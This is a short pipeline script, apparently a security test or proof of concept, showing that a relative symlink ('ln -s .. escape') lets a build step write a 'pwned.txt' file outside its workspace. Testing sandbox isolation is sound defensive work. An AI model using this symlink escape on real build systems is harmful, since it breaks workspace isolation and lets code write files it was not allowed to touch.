// A symlink inside the workspace is not a boundary.
pipeline {
    stages {
        stage("workspace-symlink-escape") {
            // The link is the whole attack. A relative target is enough, so
            sh("ln -s .. escape")
            sh("test -d escape && echo 'link resolves outside the workspace'")

            writeFile("escape/pwned.txt", "PWNED")
        }
    }
}
